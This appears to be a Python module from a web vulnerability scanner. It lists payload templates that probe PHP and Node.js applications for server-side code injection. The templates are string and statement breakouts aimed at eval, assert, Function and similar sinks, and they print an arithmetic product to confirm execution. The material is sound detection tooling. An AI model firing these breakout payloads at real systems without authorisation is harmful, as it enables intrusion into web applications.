"""Payloads for server-side code injection (PHP and JavaScript/Node).

Same proof technique as SSTI: inject an arithmetic expression the interpreter will
*evaluate* and look for the product while the literal expression is absent — that gap
means the code ran, not that our input was echoed. Each ``%s`` is filled with the
expression (e.g. ``4821*57303``, random per probe). The wrappers are language-specific
breakouts so a match points at an actual ``eval``/``Function``-style sink rather than
template rendering.
"""

from __future__ import annotations

# PHP: break out of a string literal / statement and print the product. Covers
# eval(), preg_replace('/e'), assert(), and create_function() sinks.
PHP_TEMPLATES: tuple[str, ...] = (
    "print(%s);",
    ";print(%s);",
    "';print(%s);//",
    '";print(%s);//',
    "${print(%s)}",
    "<?php print(%s);?>",
)

# JavaScript / Node: statement, string-concatenation, and template-literal breakouts.
# Covers eval(), Function(), vm.runInContext(), and unsafe template compilation.
JS_TEMPLATES: tuple[str, ...] = (
    ";%s;",
    "'+%s+'",
    '"+%s+"',
    "${%s}",
    "-%s-",
)
